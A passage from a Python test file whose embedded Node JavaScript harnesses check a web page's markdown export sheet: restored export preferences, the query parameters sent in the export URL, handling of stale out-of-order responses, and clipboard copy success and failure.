  if (!p2.scopeAll.classList.contains('active') || !p2.optRedact.checked || p2.optThinking.checked || p2.optTools.checked) {
    throw new Error('export prefs not restored on fresh VM');
  }
  const lastUrl = p2.fetchUrls[p2.fetchUrls.length - 1] || '';
  if (!lastUrl.includes('template=clean') || !lastUrl.includes('scope=all') || !lastUrl.includes('thinking=0') || !lastUrl.includes('tools=0') || !lastUrl.includes('redact=1')) {
    throw new Error('restored prefs not sent in export URL: ' + lastUrl);
  }

  // Storage throwing must degrade gracefully without crashing controls.
  const p3 = build(true);
  await p3.procBtn.dispatch('click');
  await p3.openBtn.dispatch('click');
})().catch((e) => { console.error(e); process.exit(1); });
"""
        _run_node(self, harness, extra_js=server.PAGE_JS)

    def test_export_copy_pending_out_of_order_success_and_failure(self):
        harness = _NODE_DOM_PREAMBLE + r"""
const js = fs.readFileSync(process.argv[2], 'utf8');
const copyBtn = mkEl('button');
const openBtn = mkEl('button');
const tmplStd = mkEl('button', { 'data-tmpl': 'standard' }); tmplStd.textContent = 'Standard';
const tmplClean = mkEl('button', { 'data-tmpl': 'clean' }); tmplClean.textContent = 'Clean';
const mdSheet = mkEl('div');
mdSheet.querySelectorAll = (sel) => sel === '[data-tmpl]' ? [tmplStd, tmplClean] : [];
mdSheet.querySelector = (sel) => sel.includes('clean') ? tmplClean : tmplStd;
const toast = mkEl('div');
const preview = mkEl('pre');
const optThinking = mkEl('input'); optThinking.checked = true;
const optTools = mkEl('input'); optTools.checked = true;
const optRedact = mkEl('input'); optRedact.checked = false;
const reqs = [];
const copied = [];
let failClipboard = false;

const { ctx } = makePageEnv({
  els: {
    'md-sheet': mdSheet,
    'btn-copy-md': openBtn,
    'md-preview': preview,
    'md-stats': mkEl('span'),
    'tmpl-desc': mkEl('p'),
    'btn-md-copy-now': copyBtn,
    'btn-md-download': mkEl('a'),
    'opt-thinking': optThinking,
    'opt-tools': optTools,
    'opt-redact': optRedact,
    'secret-badge': mkEl('span'),
    'opt-row-proc': mkEl('span'),
    'toast': toast,
  },
  meta: { exportBaseUrl: '/api/export.md?token=t', viewMode: 'all', curTurn: 1 },
  fetchImpl: () => { const d = defer(); reqs.push(d); return d.promise; },
  writeText: async (txt) => {
    if (failClipboard) throw new Error('clipboard denied');
    copied.push(txt);
  },
});
vm.runInNewContext(js, ctx);
const mkResp = (md) => ({ ok: true, json: async () => ({ markdown: md, lines: 1, chars: md.length, approx_tokens: 1, secrets_found: 0, redacted: false }) });

(async () => {
  await openBtn.dispatch('click');
  if (!copyBtn.disabled) throw new Error('expected disabled while pending');

  // Overlapping requests: resolve newer Clean BEFORE older Standard.
  await tmplClean.dispatch('click');
  reqs[1].resolve(mkResp('NEW_CLEAN_MD'));
  await flushMicrotasks();
  reqs[0].resolve(mkResp('STALE_STD_MD'));
  await flushMicrotasks();
  if (copyBtn.disabled || preview.textContent !== 'NEW_CLEAN_MD') {
    throw new Error('stale response overwrote newer preview: ' + preview.textContent);
  }

  // Clipboard failure must keep sheet open and show copy_failed toast.
  failClipboard = true;
  await copyBtn.dispatch('click');
  if (!mdSheet.classList.contains('open')) throw new Error('sheet closed on clipboard failure');
  if (toast.textContent !== 'Copy failed') throw new Error('missing failure toast: ' + toast.textContent);
  if (copied.length !== 0) throw new Error('unexpected clipboard write');

  // Success copies exact latest markdown once and closes sheet.
  failClipboard = false;
  await copyBtn.dispatch('click');
  if (copied.length !== 1 || copied[0] !== 'NEW_CLEAN_MD') {
    throw new Error('unexpected copied content: ' + JSON.stringify(copied));
  }
  if (mdSheet.classList.contains('open')) throw new Error('sheet should close after successful copy');

  // Refresh failure disables copy and prevents copying stale markdown.
  await openBtn.dispatch('click');
  reqs[2].resolve({ ok: false, json: async () => ({}) });
  await flushMicrotasks();
  if (!copyBtn.disabled) throw new Error('expected disabled after failed refresh');
  await copyBtn.dispatch('click');
  if (copied.length !== 1) throw new Error('copied stale markdown after failure');
})().catch((e) => { console.error(e); process.exit(1); });
"""
        _run_node(self, harness, extra_js=server.PAGE_JS)


if __name__ == "__main__":
    unittest.main()
